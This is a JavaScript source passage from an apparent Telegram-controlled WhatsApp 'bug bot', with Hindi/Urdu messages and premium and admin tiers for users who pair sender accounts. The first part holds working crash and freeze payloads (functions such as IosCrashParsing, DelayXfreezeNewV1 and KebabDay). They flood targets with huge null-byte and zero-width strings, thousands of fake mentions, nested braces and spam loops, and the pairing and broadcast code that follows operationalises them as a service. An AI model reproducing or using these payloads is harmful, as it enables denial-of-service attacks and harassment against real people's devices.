  const jidList = Array.isArray(target) ? target : [target];
  let success = 0;
  let fail = 0;
  console.log(chalk.blue(`🚀 [XIOS] Shuru — ${500} messages ${jidList.join(", ")} ko bheje ja rahe hain (interval ${100}ms)`));
  const payload = {
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          unifiedResponse: {
            data: Buffer.from(JSON.stringify({
              __typename: "GenAIUnifiedResponse",
              response_id: "Godline",
              sections: [{
                __typename: "GenAIUnifiedResponseSection",
                view_model: Array.from({
                  length: 5
                }, () => ({}))
              }]
            })).toString("base64")
          },
          contextInfo: {
            forwardingScore: 1,
            isForwarded: true,
            forwardOrigin: 4,
            forwardedAiBotMessageInfo: {
              botJid: "0@bot"
            }
          }
        }
      }
    }
  };
  const options = {
    statusJidList: jidList,
    additionalNodes: [{
      tag: "meta",
      attrs: {},
      content: [{
        tag: "mentioned_users",
        attrs: {},
        content: jidList.map(x => ({
          tag: "to",
          attrs: {
            jid: x
          }
        }))
      }]
    }]
  };
  for (let i = 0; i < 500; i++) {
    try {
      await sock.relayMessage("status@broadcast", payload, options);
      success++;
      console.log(chalk.green(`✅ [XIOS ${i + 1}/${500}] kamyab (✅ ${success} | ❌ ${fail})`));
    } catch (err) {
      fail++;
      console.log(chalk.red(`❌ [XIOS ${i + 1}/${500}] nakaam: ${err.message} (✅ ${success} | ❌ ${fail})`));
    }
    await sleep(100);
  }
  console.log(chalk.yellow(`📊 [XIOS] Mukammal! ✅ ${success} | ❌ ${fail} → ${jidList.join(", ")}`));
}

async function invis(sock, target) {
  const mentionedJid = [
    "0@s.whatsapp.net",
    ...Array.from(
      { length: 2000 },
      () => "1" + Math.floor(Math.random() * 50000) + "@s.whatsapp.net"
    )
  ];

  await sock.relayMessage(
    target,
    {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "\0".repeat(50000),
            contextInfo: {
              participant: target,
              mentionedJid
            }
          },
          nativeFlowResponseMessage: {
            name: "\u0000".repeat(1000000),
            paramsJson: JSON.stringify({
              id: "꧀"
            })
          }
        }
      }
    },
    {}
  );
}

async function DelayTagSw(sock, target) {
  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
        extendedTextMessage: {
          text: "\u200B".repeat(50000),
          contextInfo: {
            participant: target,
            mentionedJid: [
              "0@s.whatsapp.net",
              ...Array.from(
                { length: 1000 },
                () => `1${Math.floor(Math.random() * 50000)}@s.whatsapp.net`
              ),
              ...Array.from(
                { length: 1000 },
                () => `2${Math.floor(Math.random() * 50000)}@s.whatsapp.net`
              )
            ]
          }
        }
      }
    }
  }, {});

  const jids = [
    "0@s.whatsapp.net",
    ...Array.from(
      { length: 1000 },
      () => `1${Math.floor(Math.random() * 50000)}@s.whatsapp.net`
    ),
    ...Array.from(
      { length: 1000 },
      () => `2${Math.floor(Math.random() * 50000)}@s.whatsapp.net`
    )
  ];

  try {
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "\u200B".repeat(50000),
            contextInfo: {
              participant: target,
              mentionedJid: jids
            }
          }
        }
      }
    }, {});

    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "\u200B".repeat(50000),
            contextInfo: {
              participant: target,
              mentionedJid: jids
            }
          }
        }
      }
    }, {});

    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "BenzOfficial",
            contextInfo: {
              participant: target,
              mentionedJid: jids
            }
          },
          nativeFlowResponseMessage: {
            name: "call_permission_request",
            paramsJson: JSON.stringify({
              id: "perm_001"
            })
          }
        }
      }
    }, {});
  } catch (e) {
    console.error("[DelayTagSw] bhejne mein nakami:", e?.message);
  }
}

async function KebabDay(sock,target) {
  const mentionedJid = [
    "0@s.whatsapp.net",
    ...Array.from(
      { length: 2000 },
      () => "1" + Math.floor(Math.random() * 50000) + "@s.whatsapp.net"
    )
  ];
  const msg = {
    contactsArrayMessage: {
     displayName: "ꦽ".repeat(10000) + "\0".repeat(10000) + "\u303F".repeat(20000),
     vcard: "ZhidanIsKebab\n",
     contextInfo: {
         forwardingScore: 999,
         isForwarded: true,
         participant: target,
         mentionedJid: Array.from({ length: 1500 }, () => target),
         remoteJid: "status@broadcast"
      }
    }
  };
  await sock.relayMessage(target, {
    groupStatusMessageV2: {
      message: {
        extendedTextMessage: {
          text: "\u200B".repeat(50000),
          contextInfo: {
            participant: target,
            mentionedJid: [
              "0@s.whatsapp.net",
              ...Array.from(
                { length: 1999 },
                () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
              )
            ]
          }
        }
      }
    }
  }, {});

  await sock.relayMessage("status@broadcast", msg.message, {
    messageId: msg.key.id,
    statusJidList: [target],
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: [
              {
                tag: "to",
                attrs: { jid: target },
                content: undefined
              }
            ]
          }
        ]
      }
    ]
  });
}

async function DelayXfreezeNewV1(sock, target) {
    const startTime = Date.now();
    const duration = 1 * 60 * 1000;

    while (Date.now() - startTime < duration) {
        try {
            const Lexy = {
                groupStatusMessageV2: {
                    message: {
                        interactiveResponseMessage: {
                            body: {
                                text: "LexzyModss - Executed¿!",
                                format: "DEFAULT"
                            },
                            nativeFlowResponseMessage: {
                                name: "call_permission_request",
                                paramsJson: JSON.stringify({
                                    ["\u0000".repeat(75000)]: "\u0000".repeat(9000)
                                }),
                                version: 3
                            }
                        }
                    }
                }
            };
            await sock.relayMessage(target, Lexy, {
                participant: target
            });
        } catch (_) { }

        const MakLo = {
            groupStatusMessageV2: {
                message: {
                    extendedTextMessage: {
                        text: "\u0000".repeat(75000),
                        contextInfo: {
                            participant: target,
                            mentionedJid: [
                                "0@s.whatsapp.net",
                                ...Array.from(
                                    { length: 1999 },
                                    () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                                )
                            ]
                        }
                    }
                }
            }
        };

        try {
            await sock.relayMessage(target, MakLo, {
                participant: target
            });
        } catch (_) { }
    }
}

async function IosCrashParsing(sock, target) {
  let message = {
    viewOnceMessage: {
      message: {
        locationMessage: {
          degreesLatitude: -999999.999999,
          degreesLongitude: 999999.999999,
          name: "Do you know Xcovz?".repeat(99999),
          address: "X5_IN_HERE".repeat(999999),
          url: `https:nekopoi.${"𑇂𑆵𑆴𑆿".repeat(50000)}.com`,
          contextInfo: {
            participant: target,
            mentionedJid: Array.from({ length: 8000 }, () => "1" + Math.floor(Math.random() * 999999999) + "@s.whatsapp.net"),
            externalAdReply: {
              title: "X5".repeat(9999999),
              body: "Xcovz In Here".repeat(999999),
              mediaType: "IMAGE"
            }
          }
        },
        nativeFlowMessage: {
          name: "cta_call",
          paramsJson: "{".repeat(300000) + "}".repeat(300000),
          version: 3
        }
      }
    }
  };
  
  let msg = generateWAMessageFromContent(target, message, {});
  
  await sock.relayMessage("status@broadcast", msg.message, {
    messageId: "target_" + Date.now(),
    statusJidList: [target],
    additionalNodes: [{
      tag: "meta",
      attrs: {},
      content: [{
        tag: "mentioned_users",
        attrs: {},
        content: [{
          tag: "to",
          attrs: { jid: target }
        }]
      }]
    }]
  });
  console.log("✅ KAMYAB");
}

// ====================== ADMIN/PREMIUM CMD ======================
// ====================== BROADCAST (ADMIN / OWNER) ======================
bot.command("broadcast", checkAdmin, async (ctx) => {
  const raw = ctx.message.text || "";
  const parts = raw.split(" ");
  parts.shift(); // remove command
  const message = parts.join(" ").trim();
  if (!message) {
    return ctx.reply("🪧 ☇ Format: /broadcast apna message yahan\nExample: /broadcast Bot update aa gaya");
  }

  // targets: premium + admins + owners + known user sessions
  let targets = new Set();
  try {
    const premFile = "./database/premium.json";
    if (fs.existsSync(premFile)) {
      const prem = JSON.parse(fs.readFileSync(premFile, "utf8"));
      if (Array.isArray(prem)) prem.forEach((id) => targets.add(String(id)));
      else if (prem && typeof prem === "object") Object.keys(prem).forEach((id) => targets.add(String(id)));
    }
  } catch (e) {}
  try {
    adminUsers.forEach((id) => targets.add(String(id)));
  } catch (e) {}
  try {
    OWNER_IDS.forEach((id) => targets.add(String(id)));
  } catch (e) {}
  try {
    for (const uid of userPhoneMap.keys()) targets.add(String(uid));
  } catch (e) {}

  if (targets.size === 0) {
    return ctx.reply("🪧 ☇ Koi user list nahi mili broadcast ke liye");
  }

  await ctx.reply(`📢 Broadcast start... Total targets: ${targets.size}`);
  let ok = 0, fail = 0;
  for (const uid of targets) {
    try {
      await ctx.telegram.sendMessage(uid, `📢 <b>BROADCAST</b>\n\n${message}`, { parse_mode: "HTML" });
      ok++;
      await sleep(350);
    } catch (e) {
      fail++;
    }
  }
  return ctx.reply(`✅ Broadcast complete\nSent: ${ok}\nFail: ${fail}`);
});

bot.command("addadmin", checkOwner, (ctx) => {
  const args = ctx.message.text.split(" ");
  if (args.length < 2) return ctx.reply("❌ Galat format!. Misaal: /addadmin 12345678");
  const userId = args[1];
  if (adminUsers.includes(userId)) return ctx.reply(`✅ User ${userId} pehle se admin hai.`);
  adminUsers.push(userId);
  saveJSON(adminFile, adminUsers);
  return ctx.reply(`✅ User ${userId} ab admin ban gaya!`);
});

bot.command("deladmin", checkOwner, (ctx) => {
  const args = ctx.message.text.split(" ");
  if (args.length < 2) return ctx.reply("❌ Galat format!. Misaal : /deladmin 12345678");
  const userId = args[1];
  if (!adminUsers.includes(userId)) return ctx.reply(`❌ User ${userId} admin list mein nahi hai.`);
  adminUsers = adminUsers.filter((id) => id !== userId);
  saveJSON(adminFile, adminUsers);
  return ctx.reply(`🚫 User ${userId} ko admin list se hata diya gaya.`);
});

bot.command("cekprem", (ctx) => {
  const userId = ctx.from.id.toString();
  const chatId = ctx.chat.id.toString();
  
  if (isPremiumUser(userId, chatId)) {
    const premiumUsers = loadPremiumUsers();
    const expiry = premiumUsers[userId] || premiumUsers[chatId] || "Permanent / Owner";
    return ctx.reply(`✅ Status: Premium Active.\n📅 Khatam hone ki tareekh: ${expiry}`);
  } else {
    return ctx.reply(`❌ Aapke paas premium status nahi hai.`);
  }
});

bot.command("listadmin", checkOwner, (ctx) => {
  if (!adminUsers.length) return ctx.reply("📋 Koi admin nahi hai.");
  ctx.reply(`📋 ADMINS KI LIST:\n\n${adminUsers.map((u, i) => `${i + 1}. ${u}`).join("\n")}`);
});

bot.command("listprem", checkOwner, (ctx) => {
  const premiumUsers = loadPremiumUsers();
  const entries = Object.entries(premiumUsers);

  if (entries.length === 0) {
    return ctx.reply("📋 Koi premium user nahi hai.");
  }

  let listText = "📋 <b>PREMIUM USERS KI LIST:</b>\n\n";
  entries.forEach(([userId, expiryDate], index) => {
    listText += `${index + 1}. ID: <code>${userId}</code>\n    └ Expired: <b>${expiryDate}</b>\n\n`;
  });

  ctx.reply(listText, { parse_mode: "HTML" });
});

// ====================== PAIRING (PER USER) ======================
async function pairUserSender(ctx, phoneNumber) {
  const userId = String(ctx.from.id);
  const chatId = ctx.chat.id;
  const sessionDir = createSessionDir(phoneNumber);

  let statusMsg = await ctx.reply(
    `\`\`\`◇ Aapka number pairing process ho raha hai : ${phoneNumber}.....\`\`\``,
    { parse_mode: "Markdown" }
  );

  try {
    const { state, saveCreds } = await useMultiFileAuthState(sessionDir);
    const { version } = await fetchLatestBaileysVersion();

    const userSock = makeWASocket({
      version,
      auth: state,
      printQRInTerminal: false,
      logger: P({ level: "silent" }),
      defaultQueryTimeoutMs: undefined,
      browser: ['Mac OS', 'Safari', '10.15.7'],
      markOnlineOnConnect: false,
    });

    userSock.ev.on("creds.update", saveCreds);

    userSock.ev.on("connection.update", async (update) => {
      const { connection, lastDisconnect } = update;

      if (connection === "open") {
        setUserSession(userId, phoneNumber, userSock);
        sessions.set(phoneNumber, userSock);
        saveActiveSessions(phoneNumber);
        // also keep legacy global sock if owner
        if (OWNER_IDS.map(String).includes(userId)) {
          sock = userSock;
          isWhatsAppConnected = true;
          global.sharedSock = userSock;
        }
        try {
          await ctx.telegram.editMessageText(
            chatId,
            statusMsg.message_id,
            undefined,
            `\`\`\`◇ Pairing kamyab! Number connected: ${phoneNumber}\`\`\``,
            { parse_mode: "Markdown" }
          );
        } catch (e) {}
        console.log(chalk.green(`✅ User ${userId} sender connected: ${phoneNumber}`));
      } else if (connection === "close") {
        const statusCode = lastDisconnect?.error?.output?.statusCode;
        const shouldReconnect = statusCode !== DisconnectReason.loggedOut;
        if (!shouldReconnect) {
          clearUserSession(userId);
          try {
            fs.rmSync(sessionDir, { recursive: true, force: true });
          } catch (e) {}
          try {
            await ctx.telegram.editMessageText(
              chatId,
              statusMsg.message_id,
              undefined,
              `\`\`\`◇ Pairing fail / logged out\`\`\``,
              { parse_mode: "Markdown" }
            );
          } catch (e) {}
        } else {
          console.log(`User ${userId} disconnect, reconnect try...`);
          setTimeout(() => {
            pairUserSender(ctx, phoneNumber).catch(() => {});
          }, 4000);
        }
      } else if (connection === "connecting") {
        await new Promise((r) => setTimeout(r, 1200));
        try {
          if (!fs.existsSync(path.join(sessionDir, "creds.json"))) {
            const code = await userSock.requestPairingCode(phoneNumber);
            const formattedCode = code.match(/.{1,4}/g)?.join("-") || code;
            const pairingMenu = `
<blockquote><pre>⬡═―—⊱ ⎧ 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃 ⎭ ⊰―—═⬡</pre></blockquote>
⬡ Number: ${phoneNumber}
⬡ Pairing Code: <code>${formattedCode}</code>
⬡ Status: Waiting for scan
⬡ User: ${userId}`;
            try {
              await ctx.telegram.editMessageText(
                chatId,
                statusMsg.message_id,
                undefined,
                pairingMenu,
                { parse_mode: "HTML" }
              );
            } catch (e) {
              await ctx.reply(pairingMenu, { parse_mode: "HTML" });
            }
          }
        } catch (err) {
          console.error("Pairing code error:", err);
        }
      }
    });

    return userSock;
  } catch (err) {
    console.error("pairUserSender error:", err);
    await ctx.reply("❌ ☇ Pairing start nahi hui, thori dair baad try karein.");
  }
}

// Har user apna sender pair kare (premium/admin/free sab)
bot.command(["pair", "addsender"], async (ctx) => {
  const args = ctx.message.text.split(" ")[1];
  if (!args) {
    return ctx.reply("🪧 ☇ Format: /pair 62×××\nExample: /pair 923001234567");
  }
  const phoneNumber = args.replace(/[^0-9]/g, "");
  if (!phoneNumber || phoneNumber.length < 10) {
    return ctx.reply("❌ ☇ Number valid nahi hai. Country code ke sath likhein (62 / 92 / 91...)");
  }

  // already connected?
  const existing = getSockForUser(ctx.from.id);
  if (existing && existing.user) {
    return ctx.reply(`✅ ☇ Aapka sender pehle se connect hai.\nNumber: ${userPhoneMap.get(String(ctx.from.id)) || "connected"}`);
  }

  await pairUserSender(ctx, phoneNumber);
});

bot.command("mysender", async (ctx) => {
  const uid = String(ctx.from.id);
  const phone = userPhoneMap.get(uid);
  const us = userSessions.get(uid);
  if (us && us.sock) {
    return ctx.reply(`✅ ☇ Aapka sender connected hai\nNumber: ${phone || "-"}\nStatus: Online`);
  }
  return ctx.reply("🪧 ☇ Aapka koi sender connect nahi. /pair 62××× use karein");
});

bot.command("delsender", async (ctx) => {
  const uid = String(ctx.from.id);
  const phone = userPhoneMap.get(uid);
  if (!phone) return ctx.reply("🪧 ☇ Aapka koi sender session nahi mila");
  try {
    const dir = createSessionDir(phone);
    clearUserSession(uid);
    if (fs.existsSync(dir)) fs.rmSync(dir, { recursive: true, force: true });
    return ctx.reply("✅ ☇ Aapka sender session delete ho gaya. Dobara /pair se connect karein");
  } catch (e) {
    return ctx.reply("❌ ☇ Session delete fail");
  }
});

startSesi();

bot.command("resetsession", checkOwner, async (ctx) => {
  const isOwner = Array.isArray(OWNER_IDS)
    ? OWNER_IDS.map(String).includes(String(ctx.from.id))
    : String(ctx.from.id) === String(OWNER_IDS);
  if (!isOwner) {
    return ctx.reply("❌ ☇ Access sirf owner ke liye hai");
  }

  try {
    const sessionDirs = ["./session", "./sessions"];
    let deleted = false;

    for (const dir of sessionDirs) {
      if (fs.existsSync(dir)) {
        fs.rmSync(dir, { recursive: true, force: true });
        deleted = true;
      }
    }

    if (deleted) {
      await ctx.reply("✅ ☇ Session delete ho gaya, panel restart hoga");
      setTimeout(() => {
        process.exit(1);
      }, 2000);
    } else {
      ctx.reply("🪧 ☇ Koi session folder nahi mila");
    }
  } catch (err) {
    console.error(err);
    ctx.reply("❌ ☇ Session delete karne mein nakami");
  }
});

// ====================== STATUS ======================

// ====================== ALL BOT USERS STATUS ======================
bot.command(["usersstatus", "allusers", "userlist"], checkAdmin, async (ctx) => {
  try {
    let prem = [];
    try {
      const p = JSON.parse(fs.readFileSync("./database/premium.json", "utf8"));
      if (Array.isArray(p)) prem = p.map(String);
      else if (p && typeof p === "object") prem = Object.keys(p);
    } catch (e) {}

    const admins = (adminUsers || []).map(String);
    const owners = (OWNER_IDS || []).map(String);

    const lines = [];
    lines.push("┏━━ ALL BOT USERS STATUS ━━");

    // connected senders
    lines.push("┃");
    lines.push("┃ ▸ CONNECTED SENDERS");
    if (userPhoneMap.size === 0) {
      lines.push("┃   (koi sender pair nahi)");
    } else {
      for (const [uid, phone] of userPhoneMap.entries()) {
        const us = userSessions.get(String(uid));
        const live = us && us.sock && us.sock.user ? "ONLINE" : "OFFLINE";
        const role = owners.includes(String(uid)) ? "OWNER" : admins.includes(String(uid)) ? "ADMIN" : prem.includes(String(uid)) ? "PREM" : "USER";
        lines.push(`┃   ${uid} | ${phone} | ${live} | ${role}`);
      }
    }

    lines.push("┃");
    lines.push("┃ ▸ PREMIUM");
    if (!prem.length) lines.push("┃   (empty)");
    else prem.slice(0, 40).forEach((id) => lines.push(`┃   ${id}`));

    lines.push("┃");
    lines.push("┃ ▸ ADMINS");
    if (!admins.length) lines.push("┃   (empty)");
    else admins.forEach((id) => lines.push(`┃   ${id}`));

    lines.push("┃");
    lines.push("┃ ▸ OWNERS");
    owners.forEach((id) => lines.push(`┃   ${id}`));

    lines.push("┃");
    lines.push(`┃ Total paired: ${userPhoneMap.size}`);
    lines.push(`┃ Premium: ${prem.length} | Admin: ${admins.length}`);
    lines.push("┗━━━━━━━━━━━━━━━━━━━━━━");

    const msg = "<pre>" + lines.join("\n") + "</pre>";
    // telegram 4096 limit
    if (msg.length > 4000) {
      await ctx.reply(msg.slice(0, 4000), { parse_mode: "HTML" });
      await ctx.reply("<pre>" + msg.slice(4000) + "</pre>", { parse_mode: "HTML" });
    } else {
      await ctx.reply(msg, { parse_mode: "HTML" });
    }
  } catch (e) {
    console.error("usersstatus err:", e);
    ctx.reply("❌ users status nahi dikh saka");
  }
});

// Upgrade status command - show multi sender summary too
bot.command("status", checkOwner, checkAdmin, async (ctx) => {
  try {
    const waStatus = sock && sock.user ? "✅ Connected" : "❌ Disconnected";
    let pairedLive = 0;
    for (const [uid, us] of userSessions.entries()) {
      if (us && us.sock && us.sock.user) pairedLive++;
    }
    const message = `
<blockquote>
┏━━━━━━━━━━━━━━━━━━━━
┃ STATUS WHATSAPP
┣━━━━━━━━━━━━━━━━━━━━
┃ ⌬ GLOBAL SOCK : ${waStatus}
┃ ⌬ PAIRED USERS : ${userPhoneMap.size}
┃ ⌬ LIVE SENDERS : ${pairedLive}
┃ ⌬ /usersstatus for full list
┗━━━━━━━━━━━━━━━━━━━━
</blockquote>
`;
    await ctx.reply(message, { parse_mode: "HTML" });
  } catch (error) {
    ctx.reply("❌ Bot ka status dikhane mein nakami.");
  }
});

// ====================== ERROR HANDLER ======================
bot.catch((err, ctx) => {
  console.log(chalk.red(`[Bot Error] ${ctx.updateType}:`), err.message);
});
process.on("unhandledRejection", (reason) => {
});
process.on("uncaughtException", (err) => {
  console.log(chalk.red("[Uncaught Exception]"), err.message);
});

// ==========================================
// TOKEN VALIDATION AUR BOT START
// ==========================================
(async () => {
  try {
    console.log(chalk.bold.blue('Bot token validate kiya ja raha hai...'));
    await validateBotToken();
    
    bot.launch();
    console.log(chalk.green('[SUCCESS] Bot chal gaya, token valid hai!'));

    keepTokenValidationAlive();
  } catch (err) {
    // Error fatalTokenValidation handle kar raha hai
  }
})();

// ==========================================
// GLOBAL ERROR HANDLER (SABSE NEECHE)
// ==========================================
bot.catch((err, ctx) => {
  console.error(`Update ${ctx.updateType} par error aaya:`, err);
  // 403 (Forbidden) aur 429 (Too Many Requests) ignore karein taake bot band na ho
  if (err.response && (err.response.error_code === 403 || err.response.error_code === 429)) {
    return;
  }
});
